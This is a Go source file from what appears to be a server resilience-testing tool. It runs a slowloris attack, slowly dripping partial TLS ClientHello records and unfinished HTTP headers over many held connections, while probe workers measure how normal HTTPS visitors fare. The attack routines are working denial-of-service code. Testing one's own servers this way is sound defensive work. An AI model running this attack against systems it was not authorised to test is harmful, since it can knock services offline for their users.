package main

import (
	"context"
	"crypto/tls"
	"encoding/binary"
	"fmt"
	"net"
	"sync"
	"sync/atomic"
	"time"
)

// SlowlorisSummary captures adversarial socket activity during slowloris mode.
type SlowlorisSummary struct {
	TargetConns     int    `json:"target_conns"`
	Variant         string `json:"variant"`
	PeakActiveConns int64  `json:"peak_active_conns"`
	TotalOpened     uint64 `json:"total_opened"`
	TotalEvicted    uint64 `json:"total_evicted"`
	DialErrors      uint64 `json:"dial_errors"`
	BytesDripped    uint64 `json:"bytes_dripped"`
}

// buildPartialClientHello creates a valid-looking TLS 1.3 ClientHello record prefix
// whose length header claims more bytes than initially sent, suitable for dripping.
func buildPartialClientHello() []byte {
	// Record claims 512-byte handshake message, ClientHello claims 508-byte body.
	buf := make([]byte, 5+512)
	buf[0] = tlsRecordHandshake
	buf[1] = 0x03
	buf[2] = 0x01
	binary.BigEndian.PutUint16(buf[3:5], 512)
	buf[5] = tlsHSClientHello
	buf[6] = 0x00
	buf[7] = 0x01
	buf[8] = 0xfc // 508 bytes
	buf[9] = 0x03
	buf[10] = 0x03 // legacy_version TLS 1.2
	for i := 11; i < len(buf); i++ {
		buf[i] = byte((i*31 + 7) & 0xff)
	}
	return buf
}

// RunSlowloris opens N slow-dripping adversarial connections while simultaneously running
// normal TLS 1.3 HTTPS visitors and measuring whether normal visitors remain fast & unblocked.
func RunSlowloris(ctx context.Context, cfg *Config) (*WorkerMetrics, *SlowlorisSummary, error) {
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration+cfg.SlowWarmup)
	defer cancel()

	var (
		activeConns  atomic.Int64
		peakActive   atomic.Int64
		totalOpened  atomic.Uint64
		totalEvicted atomic.Uint64
		dialErrors   atomic.Uint64
		bytesDripped atomic.Uint64
	)

	updatePeak := func(cur int64) {
		for {
			prev := peakActive.Load()
			if cur <= prev {
				return
			}
			if peakActive.CompareAndSwap(prev, cur) {
				return
			}
		}
	}

	partialCH := buildPartialClientHello()
	slowTLSCfg := NewFreshTLSConfig(cfg)

	// Start N slowloris attacker goroutines.
	var slowWG sync.WaitGroup
	slowWG.Add(cfg.SlowConns)
	for i := 0; i < cfg.SlowConns; i++ {
		useHTTP := cfg.SlowVariant == SlowVariantHTTPHdr ||
			(cfg.SlowVariant == SlowVariantMixed && i%2 == 1)

		go func(id int, httpMode bool) {
			defer slowWG.Done()
			// Stagger initial connects slightly (over up to 150ms) to avoid artificial localhost SYN spike.
			if cfg.SlowConns > 1 {
				stagger := time.Duration(id%50) * 3 * time.Millisecond
				t := time.NewTimer(stagger)
				select {
				case <-t.C:
				case <-runCtx.Done():
					t.Stop()
					return
				}
			}

			dialer := &net.Dialer{Timeout: cfg.Timeout}
			dripInterval := cfg.SlowDrip
			if dripInterval <= 0 {
				dripInterval = 1 * time.Second
			}

			for runCtx.Err() == nil {
				if httpMode {
					runSlowHTTPHdrOnce(runCtx, cfg, dialer, slowTLSCfg, dripInterval,
						&activeConns, updatePeak, &totalOpened, &totalEvicted, &dialErrors, &bytesDripped)
				} else {
					runSlowHalfCHOnce(runCtx, cfg, dialer, partialCH, dripInterval,
						&activeConns, updatePeak, &totalOpened, &totalEvicted, &dialErrors, &bytesDripped)
				}
				if runCtx.Err() != nil {
					return
				}
				if cfg.SlowReopenDelay > 0 {
					t := time.NewTimer(cfg.SlowReopenDelay)
					select {
					case <-t.C:
					case <-runCtx.Done():
						t.Stop()
						return
					}
				}
			}
		}(i, useHTTP)
	}

	// Wait for warmup so slowloris sockets are actively holding connections before probes start.
	if cfg.SlowWarmup > 0 {
		t := time.NewTimer(cfg.SlowWarmup)
		select {
		case <-t.C:
		case <-runCtx.Done():
			t.Stop()
		}
	}

	// Run normal HTTPS visitors concurrently for cfg.Duration.
	probeCtx, probeCancel := context.WithTimeout(runCtx, cfg.Duration)
	defer probeCancel()

	pacer := StartPacer(probeCtx, cfg.ProbeRate, max(cfg.ProbeWorkers*2, 32))
	probeTLS := NewFreshTLSConfig(cfg)
	probeSpec := RequestSpec{
		Method:    "GET",
		Path:      cfg.Path,
		AcceptEnc: "br",
		KeepAlive: false,
	}

	perWorker := make([]*WorkerMetrics, cfg.ProbeWorkers)
	var probeWG sync.WaitGroup
	probeWG.Add(cfg.ProbeWorkers)

	for i := 0; i < cfg.ProbeWorkers; i++ {
		wm := NewWorkerMetrics()
		perWorker[i] = wm
		go func(m *WorkerMetrics) {
			defer probeWG.Done()
			for {
				if pacer != nil {
					if _, ok := <-pacer; !ok {
						return
					}
				} else if probeCtx.Err() != nil {
					return
				}
				res, err := DoOneShotTLS13(probeCtx, cfg, probeTLS, probeSpec)
				if err != nil {
					if isContextDone(probeCtx, err) {
						m.ShutdownAborted++
						return
					}
					m.RecordErr("normal_visitor", err)
					continue
				}
				if res.DidHandshake {
					m.RecordHandshake(res.HandshakeDur, res.DidResume)
				}
				if res.StatusCode >= 200 && res.StatusCode < 400 {
					m.RecordOK("normal_visitor", res.StatusCode, res.TTFB, res.TotalDur, res.BytesRead)
				} else {
					m.StatusCodes[res.StatusCode]++
					m.RecordErr("normal_visitor", fmt.Errorf("status %d", res.StatusCode))
				}
			}
		}(wm)
	}

	probeWG.Wait()
	// Stop all slowloris attackers now that probe window finished.
	cancel()
	slowWG.Wait()

	total := NewWorkerMetrics()
	for _, wm := range perWorker {
		total.Merge(wm)
	}

	summary := &SlowlorisSummary{
		TargetConns:     cfg.SlowConns,
		Variant:         string(cfg.SlowVariant),
		PeakActiveConns: peakActive.Load(),
		TotalOpened:     totalOpened.Load(),
		TotalEvicted:    totalEvicted.Load(),
		DialErrors:      dialErrors.Load(),
		BytesDripped:    bytesDripped.Load(),
	}
	return total, summary, nil
}

func runSlowHalfCHOnce(
	ctx context.Context,
	cfg *Config,
	dialer *net.Dialer,
	partialCH []byte,
	dripInterval time.Duration,
	activeConns *atomic.Int64,
	updatePeak func(int64),
	totalOpened, totalEvicted, dialErrors, bytesDripped *atomic.Uint64,
) {
	conn, err := dialer.DialContext(ctx, "tcp", cfg.Addr)
	if err != nil {
		if ctx.Err() == nil {
			dialErrors.Add(1)
		}
		return
	}
	defer conn.Close()
	if tc, ok := conn.(*net.TCPConn); ok {
		_ = tc.SetNoDelay(true)
	}

	cur := activeConns.Add(1)
	updatePeak(cur)
	totalOpened.Add(1)
	defer activeConns.Add(-1)

	// Send initial partial ClientHello prefix (24 bytes of a 517-byte record).
	pos := 24
	if _, err := conn.Write(partialCH[:pos]); err != nil {
		if ctx.Err() == nil {
			totalEvicted.Add(1)
		}
		return
	}
	bytesDripped.Add(uint64(pos))

	// Monitor peer close in background so we detect server timeout/eviction promptly.
	closedCh := make(chan struct{})
	go func() {
		defer close(closedCh)
		var b [16]byte
		for {
			_, rerr := conn.Read(b[:])
			if rerr != nil {
				return
			}
		}
	}()

	ticker := time.NewTicker(dripInterval)
	defer ticker.Stop()

	for pos < len(partialCH)-1 {
		select {
		case <-ctx.Done():
			return
		case <-closedCh:
			if ctx.Err() == nil {
				totalEvicted.Add(1)
			}
			return
		case <-ticker.C:
			_ = conn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
			if _, err := conn.Write(partialCH[pos : pos+1]); err != nil {
				if ctx.Err() == nil {
					totalEvicted.Add(1)
				}
				return
			}
			pos++
			bytesDripped.Add(1)
		}
	}
	// Hold until closed or test ends.
	select {
	case <-ctx.Done():
	case <-closedCh:
		if ctx.Err() == nil {
			totalEvicted.Add(1)
		}
	}
}

func runSlowHTTPHdrOnce(
	ctx context.Context,
	cfg *Config,
	dialer *net.Dialer,
	tlsCfg *tls.Config,
	dripInterval time.Duration,
	activeConns *atomic.Int64,
	updatePeak func(int64),
	totalOpened, totalEvicted, dialErrors, bytesDripped *atomic.Uint64,
) {
	rawConn, err := dialer.DialContext(ctx, "tcp", cfg.Addr)
	if err != nil {
		if ctx.Err() == nil {
			dialErrors.Add(1)
		}
		return
	}
	if tc, ok := rawConn.(*net.TCPConn); ok {
		_ = tc.SetNoDelay(true)
	}
	_ = rawConn.SetDeadline(time.Now().Add(cfg.Timeout))
	tlsConn := tls.Client(rawConn, tlsCfg)
	if err := tlsConn.HandshakeContext(ctx); err != nil {
		_ = rawConn.Close()
		if ctx.Err() == nil {
			dialErrors.Add(1)
		}
		return
	}
	defer tlsConn.Close()
	_ = tlsConn.SetDeadline(time.Time{})

	cur := activeConns.Add(1)
	updatePeak(cur)
	totalOpened.Add(1)
	defer activeConns.Add(-1)

	prefix := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: %s\r\n", cfg.Path, cfg.HostHeader)
	if _, err := tlsConn.Write([]byte(prefix)); err != nil {
		if ctx.Err() == nil {
			totalEvicted.Add(1)
		}
		return
	}
	bytesDripped.Add(uint64(len(prefix)))

	closedCh := make(chan struct{})
	go func() {
		defer close(closedCh)
		var b [64]byte
		for {
			_, rerr := tlsConn.Read(b[:])
			if rerr != nil {
				return
			}
		}
	}()

	// Drip endless partial HTTP header bytes (1 byte per dripInterval, never sending \r\n\r\n).
	hdrChunk := []byte("X-Slowloris-Pad: aaaaaaaaaaaaaaaa\r\n")
	idx := 0
	ticker := time.NewTicker(dripInterval)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			return
		case <-closedCh:
			if ctx.Err() == nil {
				totalEvicted.Add(1)
			}
			return
		case <-ticker.C:
			_ = tlsConn.SetWriteDeadline(time.Now().Add(cfg.Timeout))
			if _, err := tlsConn.Write(hdrChunk[idx : idx+1]); err != nil {
				if ctx.Err() == nil {
					totalEvicted.Add(1)
				}
				return
			}
			idx = (idx + 1) % len(hdrChunk)
			bytesDripped.Add(1)
		}
	}
}
